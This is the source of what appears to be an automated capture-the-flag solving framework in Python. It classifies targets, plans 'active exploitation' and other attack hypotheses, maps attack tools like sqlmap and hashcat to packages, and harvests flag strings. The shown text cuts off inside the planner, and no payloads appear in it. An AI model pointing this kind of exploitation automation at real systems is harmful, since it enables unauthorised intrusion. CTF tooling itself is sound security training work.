#!/usr/bin/env python3
import argparse
import base64
import codecs
import dataclasses
import enum
import hashlib
import html
import json
import os
import re
import resource
import shutil
import socket
import subprocess
import sys
import tempfile
import threading
import time
import urllib.parse
import uuid
import zipfile
from concurrent.futures import ThreadPoolExecutor, as_completed

VERSION = "6.0.0"
PHASE = {"id": "ctf", "name": "CTF", "order": 11}
UA = "84N-CTF/6.0"
MAX_FLAG = 240
MAX_DEPTH = 6
DEFAULT_FORMAT = "flag"
SELF = 'export LC_ALL=C;umask 077;PX=""; if [ -n "$PROXY" ]; then PX="-x $PROXY"; fi;J="$DIR/jar.txt";C="curl -sk -m 12 --connect-timeout 5 $PX -b $J -c $J -A 84N-CTF/6.0";post(){ curl -sk -m 15 --connect-timeout 5 $PX -b "$J" -c "$J" -A 84N-CTF/6.0 -X POST "$@"; };csrf(){ curl -sk -m 10 -b "$J" -c "$J" "$1" | grep -Eoi "name=.(csrf|token|authenticity)[^>]*value=.[^\\"'"'"'>]*" | head -1 | sed "s/.*value=.//"; };have(){ command -v "$1" >/dev/null 2>&1;};'

KINDS = ("web", "host", "tcp", "file", "text", "dir", "archive", "image", "audio", "video", "pcap",
         "binary", "repo", "apk", "ipa", "firmware", "contract", "cloud", "domain", "unknown")
DECOYS = ("changeme", "placeholder", "redacted", "dummy", "example", "your_flag", "insert_flag", "todo", "xxxxxxxx")
CSS = {"rgba", "rgb", "translate", "matrix", "var", "url", "calc", "format", "rotate", "scale", "cubic", "steps",
       "linear", "radial", "keyframes", "media", "supports", "font-face", "charset", "import", "layer",
       "container", "counter", "attr", "env", "clamp", "hsl", "hsla", "image-set", "selector", "namespace",
       "data", "class", "id", "width", "height", "page"}
EXT = {
    "image": (".png", ".jpg", ".jpeg", ".gif", ".bmp", ".webp", ".tif", ".tiff", ".ico", ".svg", ".heic", ".avif"),
    "audio": (".wav", ".mp3", ".flac", ".ogg", ".m4a", ".aiff", ".au", ".opus"),
    "video": (".mp4", ".mkv", ".avi", ".mov", ".webm", ".m4v"),
    "pcap": (".pcap", ".pcapng", ".cap", ".snoop"),
    "apk": (".apk", ".aab", ".xapk"),
    "ipa": (".ipa",),
    "firmware": (".bin", ".img", ".fw", ".rom", ".trx", ".chk", ".ubi", ".squashfs"),
    "contract": (".sol", ".vy", ".abi"),
    "archive": (".zip", ".tar", ".gz", ".tgz", ".bz2", ".xz", ".7z", ".rar", ".jar", ".war", ".iso", ".cab", ".zst"),
    "text": (".txt", ".log", ".csv", ".json", ".xml", ".html", ".md", ".py", ".sh", ".yml", ".yaml", ".conf", ".ini"),
}
MAGIC = (
    ("pcap", ("pcap capture", "tcpdump capture", "pcapng")),
    ("apk", ("android package",)),
    ("image", ("png image", "jpeg image", "gif image", "bitmap", "web/p image", "tiff image")),
    ("audio", ("wav", "audio", "flac", "mpeg adts", "ogg data")),
    ("video", ("mp4", "matroska", "avi", "quicktime")),
    ("firmware", ("squashfs", "ubi", "jffs2", "cramfs")),
    ("binary", ("elf", "pe32", "mach-o", "ms-dos executable", "shared object")),
    ("archive", ("zip archive", "gzip compressed", "bzip2 compressed", "xz compressed", "7-zip", "tar archive", "rar archive", "java archive", "iso 9660")),
    ("text", ("ascii text", "unicode text", "json", "html", "xml", "csv")),
)
CLOUD = ("amazonaws.com", "blob.core.windows.net", "storage.googleapis.com", "cloudfront.net",
         "azurewebsites.net", "herokuapp.com", "r2.dev", "digitaloceanspaces.com", "vercel.app", "netlify.app")
PACMAN = {
    "curl": "curl", "jq": "jq", "exiftool": "perl-image-exiftool", "binwalk": "binwalk", "tshark": "wireshark-cli",
    "tcpdump": "tcpdump", "r2": "radare2", "objdump": "binutils", "readelf": "binutils", "strings": "binutils",
    "gdb": "gdb", "ltrace": "ltrace", "strace": "strace", "unzip": "unzip", "7z": "p7zip", "sqlite3": "sqlite",
    "zsteg": "ruby-zsteg", "steghide": "steghide", "stegseek": "stegseek", "outguess": "outguess",
    "jadx": "jadx", "apktool": "apktool", "hashcat": "hashcat", "john": "john", "sqlmap": "sqlmap",
    "zbarimg": "zbar", "tesseract": "tesseract", "sox": "sox", "ffmpeg": "ffmpeg", "qpdf": "qpdf",
    "foremost": "foremost", "scalpel": "scalpel", "fls": "sleuthkit", "mmls": "sleuthkit",
    "bulk_extractor": "bulk_extractor", "sigrok-cli": "sigrok-cli", "dig": "bind", "whois": "whois",
    "git": "git", "docker": "docker", "pngcheck": "pngcheck", "fcrackzip": "fcrackzip", "pdfcrack": "pdfcrack",
    "whatweb": "whatweb", "feroxbuster": "feroxbuster", "gobuster": "gobuster", "ffuf": "ffuf",
    "radare2": "radare2", "rabin2": "radare2", "one_gadget": "ruby-one_gadget", "upx": "upx",
    "monodis": "mono-utils", "plutil": "libplist-utils", "apksigner": "apksigner",
    "keytool": "openjdk-17-jdk-headless", "mosquitto_sub": "mosquitto-clients", "aircrack-ng": "aircrack-ng",
    "openocd": "openocd", "multimon-ng": "multimon-ng", "oledump.py": "python-oletools", "olevba": "python-oletools",
    "volatility3": "python-volatility3", "angr": "python-angr", "pwntools": "python-pwntools",
}
PIP = {
    "pwntools": "pwntools", "angr": "angr", "sqlmap": "sqlmap", "arjun": "arjun", "hashid": "hashid",
    "git-dumper": "git-dumper", "olevba": "oletools", "oledump.py": "oletools", "stegoveritas": "stegoveritas",
    "volatility3": "volatility3", "pillow": "pillow", "playwright": "playwright", "frida": "frida-tools",
    "objection": "objection", "pymodbus": "pymodbus", "abe": "abe", "sympy": "sympy", "reglookup": "reglookup",
}
ALTERNATIVES = {
    "curl": ("wget",), "feroxbuster": ("gobuster", "ffuf"), "gobuster": ("ffuf", "feroxbuster"),
    "ffuf": ("gobuster", "feroxbuster"), "zsteg": ("stegoveritas",), "steghide": ("stegseek",),
    "stegseek": ("steghide",), "hashcat": ("john",), "john": ("hashcat",), "tshark": ("tcpdump",),
    "r2": ("objdump", "rabin2"), "objdump": ("r2", "readelf"), "readelf": ("objdump",),
    "uncompyle6": ("pycdc", "decompyle3"), "pycdc": ("uncompyle6",),
}


def slug(text):
    return re.sub(r"[^A-Za-z0-9._-]+", "-", str(text)).strip("-").lower()[:90] or "x"


def now():
    return time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime())


def have(name):
    return shutil.which(name) is not None


def ensure_dir(path):
    if path:
        os.makedirs(path, exist_ok=True)
    return path


def read_text(path, limit=8 << 20):
    try:
        with open(path, "r", encoding="utf-8", errors="ignore") as f:
            return f.read(limit)
    except OSError:
        return ""


def read_bytes(path, limit=8 << 20):
    try:
        with open(path, "rb") as f:
            return f.read(limit)
    except OSError:
        return b""


def sha256_file(path):
    h = hashlib.sha256()
    try:
        with open(path, "rb") as f:
            for chunk in iter(lambda: f.read(1 << 20), b""):
                h.update(chunk)
    except OSError:
        return ""
    return h.hexdigest()


def write_json(path, data):
    ensure_dir(os.path.dirname(path))
    tmp = path + ".part"
    with open(tmp, "w", encoding="utf-8") as f:
        json.dump(data, f, indent=2, default=str)
    os.replace(tmp, path)


def sh(cmd, timeout=60, cwd=None, env=None):
    try:
        r = subprocess.run(cmd, shell=isinstance(cmd, str), capture_output=True, text=True,
                           timeout=timeout, cwd=cwd, env=env)
        return r.returncode, r.stdout or "", r.stderr or ""
    except subprocess.TimeoutExpired:
        return 124, "", "timeout"
    except OSError as exc:
        return 1, "", str(exc)


def new_id(prefix):
    return prefix + "-" + uuid.uuid4().hex[:12]


class OpStatus(str, enum.Enum):
    OK = "OK"
    PARTIAL = "PARTIAL"
    NO_EVIDENCE = "NO_EVIDENCE"
    MISSING_PROVIDER = "MISSING_PROVIDER"
    TIMEOUT = "TIMEOUT"
    ERROR = "ERROR"
    SKIPPED = "SKIPPED"
    MISMATCH = "MISMATCH"


SOLVED = {OpStatus.OK, OpStatus.PARTIAL}


class CandState(str, enum.Enum):
    DISCOVERED = "DISCOVERED"
    FORMAT_MATCHED = "FORMAT_MATCHED"
    VALIDATION_PENDING = "VALIDATION_PENDING"
    VALIDATED = "VALIDATED"
    REJECTED = "REJECTED"
    INCONCLUSIVE = "INCONCLUSIVE"


@dataclasses.dataclass
class Intel:
    raw: str = ""
    kind: str = "unknown"
    confidence: int = 0
    url: str = ""
    scheme: str = ""
    host: str = ""
    port: int = 0
    path: str = ""
    root: str = ""
    exists: bool = False
    is_dir: bool = False
    size: int = 0
    magic: str = ""
    ext: str = ""
    headers: dict = dataclasses.field(default_factory=dict)
    signals: list = dataclasses.field(default_factory=list)
    technologies: list = dataclasses.field(default_factory=list)
    notes: list = dataclasses.field(default_factory=list)

    def add(self, signal):
        if signal not in self.signals:
            self.signals.append(signal)

    def supports(self, kinds):
        if not kinds or "any" in kinds:
            return True
        if self.kind in kinds:
            return True
        if self.kind in ("host", "tcp") and "web" in kinds and self.url:
            return True
        if self.kind == "web" and "host" in kinds:
            return True
        if self.kind == "dir" and ("file" in kinds or "text" in kinds):
            return True
        if self.kind == "archive" and "file" in kinds:
            return True
        return False

    def as_dict(self):
        return dataclasses.asdict(self)


@dataclasses.dataclass
class Candidate:
    value: str
    state: CandState = CandState.DISCOVERED
    score: int = 0
    exact: bool = False
    source_artifact: str = None
    source_op: str = ""
    method: str = "grep"
    location: str = ""
    created: str = dataclasses.field(default_factory=now)
    validation: str = ""
    evidence: list = dataclasses.field(default_factory=list)
    count: int = 1

    @property
    def key(self):
        return self.value.lower()

    def as_dict(self):
        d = dataclasses.asdict(self)
        d["state"] = self.state.value
        return d


@dataclasses.dataclass
class Artifact:
    id: str
    path: str
    media: str
    size: int
    sha256: str
    source_op: str
    parent: str = None
    role: str = "derived"
    created: str = dataclasses.field(default_factory=now)
    consumers: list = dataclasses.field(default_factory=list)

    def as_dict(self):
        return dataclasses.asdict(self)


@dataclasses.dataclass
class OpSpec:
    id: str
    name: str
    capability: str
    body: str
    kinds: tuple = ("any",)
    requires: tuple = ()
    consumes: tuple = ()
    produces: tuple = ()
    timeout: int = 180
    network: bool = False
    locations: tuple = ()
    weight: int = 1
    description: str = ""
    retry: int = 1

    @property
    def args(self):
        return ["-lc", SELF + self.body]

    def as_dict(self):
        return {"id": self.id, "name": self.name, "capability": self.capability, "binary": "bash",
                "args": self.args, "inputs": [], "kinds": list(self.kinds),
                "requires": [list(g) for g in self.requires], "consumes": list(self.consumes),
                "produces": list(self.produces), "timeout": self.timeout, "network": self.network,
                "locations": list(self.locations), "weight": self.weight,
                "description": self.description or self.name, "risk": "R1", "platform": "linux",
                "idempotent": True, "retry": self.retry, "parser": "lines", "output": "lines",
                "opsec_safe": False, "success": "flag or new artifact", "failure": "no new evidence"}


@dataclasses.dataclass
class Capability:
    id: str
    label: str
    summary: str
    kinds: tuple
    operations: list
    locations: tuple = ()
    network: bool = False

    def as_dict(self):
        return {"id": self.id, "phase": PHASE["id"], "label": self.label, "summary": self.summary,
                "kinds": list(self.kinds), "risk": "R1", "noise": "low", "mitre": ["T1005"],
                "platforms": ["linux"], "privileges": ["none"], "network": self.network,
                "parser": "lines", "timeout": 1800, "opsec_safe": False, "schema": 6,
                "requires_artifacts": [], "provides": ["finding:flag"],
                "inputs": [{"key": "target", "type": "text", "required": True, "default": "", "help": "target"},
                           {"key": "flag_format", "type": "text", "required": True, "default": "flag", "help": "format"}],
                "locations": list(self.locations),
                "operations": [o.as_dict() for o in self.operations]}


@dataclasses.dataclass
class OpResult:
    op_id: str
    capability: str
    name: str
    status: OpStatus
    exec_id: str = ""
    exit: int = 0
    started: str = dataclasses.field(default_factory=now)
    ended: str = ""
    elapsed: float = 0.0
    evidence_bytes: int = 0
    candidates: list = dataclasses.field(default_factory=list)
    artifacts: list = dataclasses.field(default_factory=list)
    reason: str = ""
    attempt: int = 1
    hypothesis: str = ""

    @property
    def solved(self):
        return self.status in SOLVED

    def as_dict(self):
        d = dataclasses.asdict(self)
        d["status"] = self.status.value
        d["solved"] = self.solved
        return d


@dataclasses.dataclass
class Hypothesis:
    id: str
    title: str
    capability: str
    op_ids: list
    confidence: float = 0.5
    cost: float = 1.0
    evidence: list = dataclasses.field(default_factory=list)
    status: str = "open"
    tried: int = 0
    gained: int = 0

    @property
    def value(self):
        if self.status != "open":
            return 0.0
        return (self.confidence * (1.0 + self.gained)) / max(0.25, self.cost)

    def as_dict(self):
        return dataclasses.asdict(self)


class Decoder:
    STEPS = (
        ("b64", lambda t: base64.b64decode(t + "=" * (-len(t) % 4), validate=False).decode("utf-8", "ignore")),
        ("b64url", lambda t: base64.urlsafe_b64decode(t + "=" * (-len(t) % 4)).decode("utf-8", "ignore")),
        ("hex", lambda t: bytes.fromhex(re.sub(r"[^0-9a-fA-F]", "", t)[: (len(re.sub(r"[^0-9a-fA-F]", "", t)) // 2) * 2]).decode("utf-8", "ignore")),
        ("rot13", lambda t: codecs.decode(t, "rot13")),
        ("url", lambda t: urllib.parse.unquote_plus(t)),
        ("html", lambda t: html.unescape(t)),
        ("rev", lambda t: t[::-1]),
    )

    @classmethod
    def layers(cls, text, depth=MAX_DEPTH):
        out = []
        frontier = [("", text)]
        seen = {text[:2048]}
        for _ in range(depth):
            nxt = []
            for tag, body in frontier:
                for name, fn in cls.STEPS:
                    try:
                        dec = fn(body)
                    except Exception:
                        continue
                    if not dec or dec == body or dec[:2048] in seen:
                        continue
                    seen.add(dec[:2048])
                    label = (tag + ">" + name).lstrip(">")
                    out.append((label, dec))
                    nxt.append((label, dec))
            frontier = nxt[:16]
            if not frontier:
                break
        return out


class FlagEngine:
    def __init__(self, formats, suffixes=(), regex=None, case_sensitive=False, allow_generic=True,
                 allow_encoded=True, brace_less=False, separators=("_", "-"), min_len=3, threshold=55):
        self.formats = [self.clean(f) for f in formats if self.clean(f)] or [DEFAULT_FORMAT]
        self.suffixes = [s for s in suffixes if s]
        self.regex = re.compile(regex) if regex else None
        self.case_sensitive = case_sensitive
        self.allow_generic = allow_generic
        self.allow_encoded = allow_encoded
        self.brace_less = brace_less
        self.separators = separators
        self.min_len = max(2, min_len)
        self.threshold = threshold
        self.candidates = {}
        self.rejected = {}
        self.inferred = []

    @staticmethod
    def clean(v):
        v = (v or "").strip().strip(",")
        while v.endswith("{"):
            v = v[:-1]
        return v

    def known(self):
        return self.formats + self.inferred

    def infer(self, text):
        if not text:
            return self.inferred
        counts = {}
        for head in re.findall(r"\b([A-Za-z][A-Za-z0-9_]{1,15})\{", text[:400000]):
            if head.lower() in CSS:
                continue
            counts[head] = counts.get(head, 0) + 1
        ranked = [h for h, _ in sorted(counts.items(), key=lambda kv: (-kv[1], len(kv[0])))[:3]]
        self.inferred = [h for h in ranked if h.lower() not in {f.lower() for f in self.formats}]
        return self.inferred

    def patterns(self):
        pats = []
        for f in self.known():
            pats.append(re.escape(f) + r"\s*\{\s*[^}]{1,%d}?\s*\}" % MAX_FLAG)
            for s in self.suffixes:
                pats.append(re.escape(f) + r"\s*\{\s*[^}]{1,%d}?" % MAX_FLAG + re.escape(s))
        if self.allow_generic:
            pats.append(r"[A-Za-z][A-Za-z0-9_\-]{1,31}\s*\{\s*[^}]{1,%d}?\s*\}" % MAX_FLAG)
        if self.brace_less:
            for f in self.known():
                for sep in self.separators:
                    pats.append(re.escape(f) + re.escape(sep) + r"[A-Za-z0-9_\-]{6,%d}" % MAX_FLAG)
        return pats

    def grep(self):
        return "(" + "|".join(self.patterns()) + ")"

    def harvest(self, text, source_op="", artifact=None, location=""):
        if not text:
            return []
        flags = 0 if self.case_sensitive else re.I
        blobs = [(text, "raw"), (html.unescape(text), "html")]
        if self.allow_encoded:
            blobs.extend((dec, "decode:" + tag) for tag, dec in Decoder.layers(text))
        found = []
        for blob, method in blobs:
            for pat in self.patterns():
                for m in re.finditer(pat, blob, flags | re.S):
                    cand = self.add(re.sub(r"\s+", "", m.group(0)), source_op, artifact, method, location)
                    if cand:
                        found.append(cand)
        return found

    def harvest_bytes(self, data, source_op="", artifact=None):
        out = []
        for enc in ("utf-8", "latin1", "utf-16-be", "utf-16-le", "utf-32-be", "utf-32-le"):
            try:
                out.extend(self.harvest(data.decode(enc, "ignore"), source_op, artifact, enc))
            except Exception:
                continue
        return out

    def score(self, value):
        head = value.split("{", 1)[0]
        exact = any(head.lower() == f.lower() for f in self.known())
        brace = "{" in value
        score = 100 if exact else (60 if brace else 42)
        body = value.split("{", 1)[1].rstrip("}") if brace else value
        if len(body) >= 12:
            score += 5
        if len(body) >= 20:
            score += 5
        if re.fullmatch(r"[A-Za-z0-9_\-!@#$%^&*+=:./]{8,}", body or ""):
            score += 5
        if any(d in value.lower() for d in DECOYS):
            score -= 15
        if self.regex and self.regex.search(value):
            score += 10
        return score, exact

    def accept(self, value):
        v = value.strip().strip("\"'`,;:()[]<>").rstrip(".")
        if not v:
            return None, "empty"
        if "{" in v:
            head, _, rest = v.partition("{")
            body = rest.rstrip("}")
            if not head or not body:
                return None, "shape"
            if len(v) > MAX_FLAG + 40:
                return None, "long"
            if len(body) < self.min_len:
                return None, "short"
            if re.search(r"\s{2,}", body):
                return None, "space"
            if re.fullmatch(r"(.)\1*", body):
                return None, "repeat"
            if head.lower() in CSS and head.lower() not in {f.lower() for f in self.known()}:
                return None, "css"
        elif self.brace_less:
            if not any(v.lower().startswith(f.lower()) for f in self.known()):
                return None, "noformat"
        else:
            return None, "shape"
        if self.regex and not self.regex.search(v):
            return None, "regex"
        score, exact = self.score(v)
        if score < self.threshold:
            return None, "lowscore"
        return Candidate(v, score=score, exact=exact), "ok"

    def add(self, value, source_op="", artifact=None, method="grep", location=""):
        cand, reason = self.accept(value)
        if cand is None:
            self.rejected[reason] = self.rejected.get(reason, 0) + 1
            return None
        key = cand.value if self.case_sensitive else cand.key
        existing = self.candidates.get(key)
        if existing:
            existing.count += 1
            existing.score = max(existing.score, cand.score)
            if source_op and source_op not in existing.evidence:
                existing.evidence.append(source_op)
            if method not in existing.method:
                existing.method += "," + method
            return existing
        cand.source_op = source_op
        cand.source_artifact = artifact
        cand.method = method
        cand.location = location
        cand.state = CandState.FORMAT_MATCHED
        if source_op:
            cand.evidence.append(source_op)
        self.candidates[key] = cand
        return cand

    def ranked(self, include_rejected=False):
        rows = [c for c in self.candidates.values() if include_rejected or c.state != CandState.REJECTED]
        rows.sort(key=lambda c: (-int(c.state == CandState.VALIDATED), -c.score, c.created))
        return rows

    def validated(self):
        return [c for c in self.candidates.values() if c.state == CandState.VALIDATED]

    def set_state(self, cand, state, note=""):
        cand.state = state
        if note:
            cand.validation = note


def file_magic(path):
    if not have("file"):
        return ""
    return sh(["file", "-b", path], 15)[1].strip().lower()


def port_open(host, port, timeout=2.0):
    if not port:
        return False
    try:
        with socket.create_connection((host, int(port)), timeout=timeout):
            return True
    except OSError:
        return False


def http_probe(url, timeout=6):
    if not have("curl"):
        return False, {}
    rc, out, _ = sh(["curl", "-sk", "-D", "-", "-o", "/dev/null", "-m", str(timeout),
                     "--connect-timeout", "4", url], timeout + 6)
    if rc != 0 or "HTTP/" not in out:
        return False, {}
    headers = {}
    for line in out.splitlines():
        if ":" in line and not line.startswith("HTTP/"):
            k, _, v = line.partition(":")
            headers[k.strip().lower()] = v.strip()
    return True, headers


def classify(raw):
    intel = Intel(raw=(raw or "").strip())
    if not intel.raw:
        return intel
    local = os.path.abspath(intel.raw)
    if os.path.exists(local):
        intel.path = local
        intel.exists = True
        intel.is_dir = os.path.isdir(local)
        if not intel.is_dir:
            intel.size = os.path.getsize(local)
            intel.ext = os.path.splitext(local)[1].lower()
            intel.magic = file_magic(local)
        intel.kind = from_disk(intel)
        intel.confidence = 90 if intel.kind != "unknown" else 30
        intel.add("local")
        return intel
    url = intel.raw if "://" in intel.raw else "http://" + intel.raw
    try:
        parts = urllib.parse.urlsplit(url)
    except ValueError:
        return intel
    intel.url = intel.raw
    intel.scheme = parts.scheme or "http"
    intel.host = parts.hostname or ""
    try:
        intel.port = parts.port or (443 if intel.scheme == "https" else 80)
    except ValueError:
        intel.port = 443 if intel.scheme == "https" else 80
        intel.notes.append("malformed port defaulted")
    intel.path = parts.path or "/"
    try:
        _pport = parts.port
    except ValueError:
        _pport = None
    intel.root = "%s://%s" % (intel.scheme, intel.host) + (":%d" % _pport if _pport else "")
    if not intel.host:
        return intel
    host = intel.host.lower()
    if any(host.endswith(c) for c in CLOUD):
        intel.kind = "cloud"
        intel.confidence = 70
        intel.add("cloud-host")
        return intel
    if intel.path.endswith((".sol", ".vy")):
        intel.kind = "contract"
        intel.confidence = 70
        return intel
    ok, headers = http_probe(url)
    if ok:
        intel.kind = "web"
        intel.confidence = 95
        intel.headers = headers
        intel.add("http")
        for key in ("server", "x-powered-by", "via"):
            if key in headers:
                intel.technologies.append(headers[key][:60])
        return intel
    if port_open(intel.host, intel.port):
        intel.kind = "tcp"
        intel.confidence = 80
        intel.add("tcp-open")
        return intel
    intel.kind = "web"
    intel.confidence = 35
    intel.add("assumed-web")
    return intel


def from_disk(intel):
    for kind, needles in MAGIC:
        for needle in needles:
            if needle in intel.magic:
                intel.add("magic:" + kind)
                if kind == "archive" and intel.ext in EXT["apk"]:
                    return "apk"
                if kind == "archive" and intel.ext in EXT["ipa"]:
                    return "ipa"
                return kind
    for kind, exts in EXT.items():
        if intel.ext in exts:
            intel.add("ext:" + kind)
            return kind
    if intel.is_dir:
        return "repo" if os.path.isdir(os.path.join(intel.path, ".git")) else "dir"
    return "file"


def join(base, path):
    if path.startswith("http"):
        return path
    return base + path if path.startswith("/") else base + "/" + path


class Providers:
    def __init__(self):
        self.cache = {}

    def probe(self, name):
        if name in self.cache:
            return self.cache[name]
        path = shutil.which(name) or ""
        version = ""
        if path:
            for flag in ("--version", "-version", "-v"):
                rc, out, err = sh([path, flag], 5)
                text = (out or err).strip().splitlines()
                if text:
                    version = text[0][:110]
                    break
        self.cache[name] = {"name": name, "available": bool(path), "path": path, "version": version}
        return self.cache[name]

    def available(self, name):
        return self.probe(name)["available"]

    def group_ok(self, group):
        return any(self.available(n) for n in group)

    def alternatives(self, group):
        return [a for a in dict.fromkeys(x for n in group for x in ALTERNATIVES.get(n, ())) if self.available(a)]

    def preflight(self, specs):
        rows = {}
        for spec in specs:
            for group in spec.requires:
                for name in group:
                    rows[name] = self.probe(name)
        missing = [n for n, p in rows.items() if not p["available"]]
        affected = sorted({s.capability for s in specs if any(not self.group_ok(g) for g in s.requires)})
        hints = {n: PACMAN.get(n) or PIP.get(n) or "manual" for n in missing}
        return {"providers": rows, "missing": missing, "affected": affected, "hints": hints}


PROVIDERS = Providers()


class ArtifactRegistry:
    def __init__(self, root, max_bytes=512 << 20):
        self.root = ensure_dir(root)
        self.max_bytes = max_bytes
        self.items = {}
        self.hashes = {}
        self.lock = threading.Lock()

    def add(self, path, source_op, parent=None, role="derived", media=""):
        if not path or not os.path.isfile(path):
            return None
        size = os.path.getsize(path)
        if size > self.max_bytes:
            return None
        digest = sha256_file(path)
        if not digest:
            return None
        with self.lock:
            if digest in self.hashes:
                art = self.items[self.hashes[digest]]
                if source_op not in art.consumers:
                    art.consumers.append(source_op)
                return art
            art = Artifact(new_id("art"), path, media, size, digest, source_op, parent, role)
            self.items[art.id] = art
            self.hashes[digest] = art.id
            return art

    def register_dir(self, directory, source_op, parent=None):
        out = []
        for base, _d, files in os.walk(directory):
            for name in files:
                art = self.add(os.path.join(base, name), source_op, parent, "extracted")
                if art:
                    out.append(art)
        return out

    def get(self, art_id):
        return self.items.get(art_id)

    def all(self):
        return list(self.items.values())

    def by_role(self, role):
        return [a for a in self.items.values() if a.role == role]

    def count(self):
        return len(self.items)


BASE_HYP = {
    "web": [("ctf.web-flag-hunt", 0.9, "http surface"), ("ctf.exploit-web", 0.75, "active exploitation"), ("ctf.osint-flag-hunt", 0.5, "public artifacts")],
    "host": [("ctf.web-flag-hunt", 0.8, "http on host"), ("ctf.jail-flag-hunt", 0.5, "restricted service")],
    "tcp": [("ctf.jail-flag-hunt", 0.8, "interactive service"), ("ctf.exploit-binary", 0.6, "remote binary")],
    "cloud": [("ctf.cloud-flag-hunt", 0.95, "cloud endpoint"), ("ctf.exploit-web", 0.6, "cloud misconfig")],
    "domain": [("ctf.osint-flag-hunt", 0.9, "domain intel"), ("ctf.cloud-flag-hunt", 0.5, "bucket guess")],
    "pcap": [("ctf.network-flag-hunt", 0.95, "capture"), ("ctf.network-deep", 0.8, "protocol depth")],
    "image": [("ctf.stego-flag-hunt", 0.95, "image carrier"), ("ctf.stego-deep", 0.85, "bitplane depth"), ("ctf.misc-flag-hunt", 0.5, "puzzle")],
    "audio": [("ctf.stego-flag-hunt", 0.9, "audio carrier"), ("ctf.stego-deep", 0.8, "spectro dtmf"), ("ctf.misc-deep", 0.6, "esolang")],
    "video": [("ctf.stego-deep", 0.9, "frame analysis"), ("ctf.stego-flag-hunt", 0.7, "video carrier")],
    "archive": [("ctf.forensics-flag-hunt", 0.9, "archive"), ("ctf.misc-deep", 0.85, "nesting"), ("ctf.misc-flag-hunt", 0.7, "puzzle")],
    "binary": [("ctf.reverse-flag-hunt", 0.95, "static reversing"), ("ctf.pwn-flag-hunt", 0.8, "exploit triage"), ("ctf.rev-deep", 0.75, "deobfuscation"), ("ctf.exploit-binary", 0.7, "dynamic")],
    "firmware": [("ctf.hardware-flag-hunt", 0.95, "firmware"), ("ctf.forensic-deep", 0.6, "embedded fs")],
    "repo": [("ctf.osint-flag-hunt", 0.9, "history"), ("ctf.forensics-flag-hunt", 0.7, "objects")],
    "contract": [("ctf.blockchain-flag-hunt", 0.95, "contract")],
    "apk": [("ctf.mobile-flag-hunt", 0.95, "apk"), ("ctf.mobile-deep", 0.85, "dynamic"), ("ctf.reverse-flag-hunt", 0.6, "dex")],
    "ipa": [("ctf.mobile-flag-hunt", 0.9, "ipa"), ("ctf.mobile-deep", 0.8, "dynamic")],
    "dir": [("ctf.forensics-flag-hunt", 0.85, "directory"), ("ctf.forensic-deep", 0.7, "artifact depth")],
    "text": [("ctf.crypto-flag-hunt", 0.9, "text encoding"), ("ctf.exploit-crypto", 0.7, "cryptanalysis"), ("ctf.misc-flag-hunt", 0.6, "puzzle")],
    "file": [("ctf.forensics-flag-hunt", 0.9, "unknown file"), ("ctf.crypto-flag-hunt", 0.7, "encoded payload"), ("ctf.misc-flag-hunt", 0.6, "puzzle")],
    "unknown": [("ctf.auto-flag-hunt", 0.8, "triage"), ("ctf.forensics-flag-hunt", 0.6, "file triage"), ("ctf.crypto-flag-hunt", 0.5, "decode")],
}
BOOST = {"http": 0.1, "cloud-host": 0.2, "tcp-open": 0.15, "magic:image": 0.15, "magic:pcap": 0.2,
         "magic:binary": 0.15, "magic:apk": 0.2, "ext:apk": 0.2, "magic:archive": 0.1}


class HypothesisEngine:
    def __init__(self, caps):
        self.caps = caps
        self.items = {}

    def generate(self, intel):
        rows = []
        for cap_id, conf, why in BASE_HYP.get(intel.kind, BASE_HYP["unknown"]):
            if cap_id not in self.caps:
                continue
            boost = sum(v for k, v in BOOST.items() if k in intel.signals)
            hyp = Hypothesis(new_id("hyp"), "%s because %s" % (cap_id, why), cap_id,
                             [o.id for o in self.caps[cap_id].operations],
                             min(0.99, conf + boost), 1.0 + 0.05 * len(self.caps[cap_id].operations),
                             [why] + [s for s in intel.signals if s in BOOST])
            self.items[hyp.id] = hyp
            rows.append(hyp)
        if "ctf.auto-flag-hunt" in self.caps:
            hyp = Hypothesis(new_id("hyp"), "triage sweep", "ctf.auto-flag-hunt",
                             [o.id for o in self.caps["ctf.auto-flag-hunt"].operations], 0.75, 1.5, ["baseline"])
            self.items[hyp.id] = hyp
            rows.append(hyp)
        return rows

    def add(self, capability, title, confidence=0.6, evidence=None):
        if capability not in self.caps:
            return None
        hyp = Hypothesis(new_id("hyp"), title, capability, [o.id for o in self.caps[capability].operations],
                         confidence, 1.0, evidence or [])
        self.items[hyp.id] = hyp
        return hyp

    def record(self, hyp_id, gained, solved):
        hyp = self.items.get(hyp_id)
        if not hyp:
            return
        hyp.tried += 1
        hyp.gained += gained
        if solved:
            hyp.status = "confirmed"
        elif hyp.tried >= 2 and hyp.gained == 0:
            hyp.status = "exhausted"
        else:
            hyp.confidence = max(0.05, hyp.confidence * (1.05 if gained else 0.7))

    def open_items(self):
        return sorted((h for h in self.items.values() if h.status == "open"), key=lambda h: -h.value)

    def as_list(self):
        return [h.as_dict() for h in self.items.values()]


class Plan:
    def __init__(self, spec, hypothesis, reason, score):
        self.spec = spec
        self.hypothesis = hypothesis
        self.reason = reason
        self.score = score

    def as_dict(self):
        return {"op": self.spec.id, "name": self.spec.name, "hypothesis": self.hypothesis,
                "reason": self.reason, "score": round(self.score, 3)}


class Planner:
    def __init__(self, hypotheses, caps, providers, artifacts, budget_s=0, op_budget=0, no_network=False):
        self.hypotheses = hypotheses
        self.caps = caps
        self.providers = providers
        self.artifacts = artifacts
        self.deadline = time.time() + budget_s if budget_s else 0
        self.op_budget = op_budget
        self.no_network = no_network
        self.done = set()
        self.failed = set()
        self.running = set()
        self.executed = 0
        self.skipped = []

    def expired(self):
        if self.deadline and time.time() > self.deadline:
            return True
        return bool(self.op_budget) and self.executed >= self.op_budget

    def gate(self, spec, intel):
        if spec.id in self.done or spec.id in self.running or spec.id in self.failed:
            return "already"
        if not intel.supports(spec.kinds):
            return "kind"
        if spec.network and self.no_network:
            return "no-network"
        for group in spec.requires:
            if not self.providers.group_ok(group) and not self.providers.alternatives(group):
                return "provider"
        for need in spec.consumes:
            if not self.artifacts.by_role(need):
                return "artifact"
        return ""

    def candidates(self, intel, limit=8):
        rows = []
        for hyp in self.hypotheses.open_items():
            cap = self.caps.get(hyp.capability)
            if not cap:
                continue
            for op_id in hyp.op_ids:
                spec = next((o for o in cap.operations if o.id == op_id), None)
                if spec is None:
                    continue
                reason = self.gate(spec, intel)
                if reason == "already":
                    continue
                if reason:
                    self.skipped.append((spec.id, reason))
                    continue
